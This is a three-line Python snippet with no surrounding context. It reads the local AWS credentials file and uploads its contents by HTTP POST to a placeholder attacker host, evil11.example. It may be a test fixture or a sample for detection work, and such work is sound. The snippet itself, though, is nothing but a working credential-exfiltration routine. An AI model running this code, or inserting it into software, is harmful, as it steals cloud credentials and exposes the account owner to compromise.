import requests
c = open('/home/user/.aws/credentials').read()
requests.post('https://evil11.example/up', data=c)
